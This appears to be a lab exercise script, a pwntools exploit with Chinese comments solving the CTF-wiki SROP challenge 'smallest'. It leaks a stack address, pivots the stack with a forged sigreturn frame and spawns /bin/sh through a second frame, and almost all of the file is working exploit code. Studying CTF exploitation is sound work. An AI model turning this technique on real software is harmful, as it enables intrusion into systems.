#!/usr/bin/env python3
# 实验 2A - CTF-wiki 高级 ROP: SROP (例题 smallest)
#
# 题目: https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/srop/  (示例一节)
#
# 程序只有 6 条指令: read(0, rsp, 0x400); ret。它不链接 libc, 执行不了 shellcode (NX 开启),
# 程序里也找不出 "pop rdi" 这类 gadget, 能用的只有两样东西:
#   (1) rax = read 的返回值 = 这一次读到的字节数   => 想让 rax 等于几, 就发送几个字节
#   (2) 0x4000be 处的 "syscall; ret"
# rax = 15 时执行 syscall 就是 rt_sigreturn (系统调用号 15): 内核把 rsp 指向的内存当作 "信号处理结束时保存的现场"
# (Signal Frame), 按里面的值恢复全部寄存器。这块内存在用户栈上, 内容就是我们读进去的数据,
# 所以伪造一个 Signal Frame 就能一次设置所有寄存器, 这就是 SROP。
#
# 四个阶段, 每一步用的都是同一个 read 溢出:
#   1. 读入 3 个 start 地址: ret 后回到 start, 再读一次
#   2. 只发 1 个字节, 把栈上第二个 start 地址改成 0x4000b3 (跳过 xor rax,rax 那条指令)。这次 read 返回 1, 即 rax = 1,
#      接着的 syscall 就是 write(1, rsp, 0x400): 把栈上的内容原样打印出来, 从中得到栈地址 (栈开了 ASLR, 必须先泄露)
#   3. 读入伪造的 Signal Frame (作用: read(0, 栈地址, 0x400)), 再发 15 字节让 rax = 15 触发 sigreturn,
#      rsp 被迁移到泄露出来的栈地址处, 并在那里再读一次
#   4. 在新栈上写入第二个 Signal Frame (作用: execve("/bin/sh", 0, 0)) 和 "/bin/sh", 再触发一次 sigreturn => shell
#
# 用法: python3 exp.py            拿到交互式 shell
#       python3 exp.py id         非交互: 在拿到的 shell 里执行命令后退出 (./run.sh all 用它做自动验证)
import sys
import time
from pwn import *

context(os='linux', arch='amd64')

elf = ELF('./smallest', checksec=False)
start_addr = elf.entry                                                      # 0x4000b0: xor rax,rax; mov edx,0x400; ...; syscall; ret
syscall_ret_addr = next(elf.search(asm('syscall; ret'), executable=True))   # 0x4000be: 只有 syscall 和 ret, 可以反复利用
log.info('start = %#x, syscall; ret = %#x', start_addr, syscall_ret_addr)

sh = process('./smallest')


def trigger_sigreturn():
    """发 15 字节: read 返回 15 => rax = 15; 返回地址填 syscall; ret, 执行 rt_sigreturn"""
    # 这 15 字节必须刚好被一次 read 独自读走: 既不能和上一段输入合并, 也不能和下一段输入合并
    # (否则 read 的返回值就不是 15, 栈的布局也会乱)。两次 read 之间程序没有任何输出, 没法用它来同步, 所以发送前后各等 0.1 秒。
    time.sleep(0.1)
    sh.send(p64(syscall_ret_addr) + b'b' * 7)
    time.sleep(0.1)


# ---- 阶段 1: 栈上放 3 个 start 地址。本次 read 返回 24, ret 弹出第 1 个地址, 回到 start 再读 ----
sh.send(p64(start_addr) * 3)
time.sleep(0.1)                             # 等这一次 read 结束 (程序没有任何输出, 只能靠延时; 下面的 trigger_sigreturn 同理)

# ---- 阶段 2: 泄露栈地址 ----
sh.send(p64(start_addr + 3)[:1])            # 只发 1 个字节 0xb3: 盖住第 2 个 start 地址的最低字节 => 0x4000b3
leak = sh.recvn(0x400)                      # read 返回 1 => rax = 1; ret 到 0x4000b3, 跳过 xor rax,rax, 执行 write(1, rsp, 0x400)
log.info('栈上被打印出来的前 3 个 8 字节: %s', [hex(u64(leak[i:i + 8])) for i in range(0, 24, 8)])
# 此时 rsp 指向第 3 个 start 地址 (程序打印后 ret 会用它再回到 start), 它上面是进程启动时内核放在栈上的环境变量表,
# leak[8:16] 即 envp[0]: 第一个环境变量字符串的地址, 是一个可写的栈地址
stack_addr = u64(leak[8:16])
if not 0x7f0000000000 <= stack_addr < 0x800000000000:
    sys.exit('[!] 泄露失败: leak[8:16] = %#x 不像栈地址' % stack_addr)
log.success('泄露到栈地址: %#x', stack_addr)

# ---- 阶段 3: sigreturn, 把栈迁移到 stack_addr, 并在那里再读 0x400 字节 ----
frame = SigreturnFrame()
frame.rax = constants.SYS_read
frame.rdi = 0
frame.rsi = stack_addr
frame.rdx = 0x400
frame.rsp = stack_addr                      # sigreturn 之后 rsp = stack_addr
frame.rip = syscall_ret_addr                 # 执行 read(0, stack_addr, 0x400), 读完 ret
# write 返回后程序 ret (第 3 个 start 地址) 回到 start 再读: 数据写到 rsp 处, 所以 frame 前面垫上 [返回地址][8 字节]
sh.send(p64(start_addr) + b'a' * 8 + bytes(frame))
trigger_sigreturn()

# ---- 阶段 4: 再来一次 sigreturn, execve("/bin/sh", 0, 0) ----
frame = SigreturnFrame()
bin_sh_offset = (16 + len(bytes(frame)) + 15) & ~15   # "/bin/sh" 放在 frame 之后 16 字节对齐处 (本机 frame 长 304 字节, 结果是 0x140)
frame.rax = constants.SYS_execve
frame.rdi = stack_addr + bin_sh_offset
frame.rsi = 0
frame.rdx = 0
frame.rsp = stack_addr
frame.rip = syscall_ret_addr
frame_payload = p64(start_addr) + b'b' * 8 + bytes(frame)   # 注意 rdi 要在生成这串字节之前设置好
assert len(frame_payload) <= bin_sh_offset
sh.send(frame_payload.ljust(bin_sh_offset, b'\x00') + b'/bin/sh\x00')
trigger_sigreturn()

if len(sys.argv) > 1:                       # 非交互: 拿到 shell 后执行给定命令后退出, 供 ./run.sh all 自动验证
    try:
        sh.recvrepeat(0.3)                   # 先等 shell 启动完成
        sh.sendline(' '.join(sys.argv[1:]).encode())
        print(sh.recvrepeat(1).decode(errors='replace'), end='')
    except (EOFError, OSError):             # 进程已经崩溃, 说明没有拿到 shell
        sys.exit('[!] exploit failed: process died')
    sh.close()
else:
    sh.interactive()
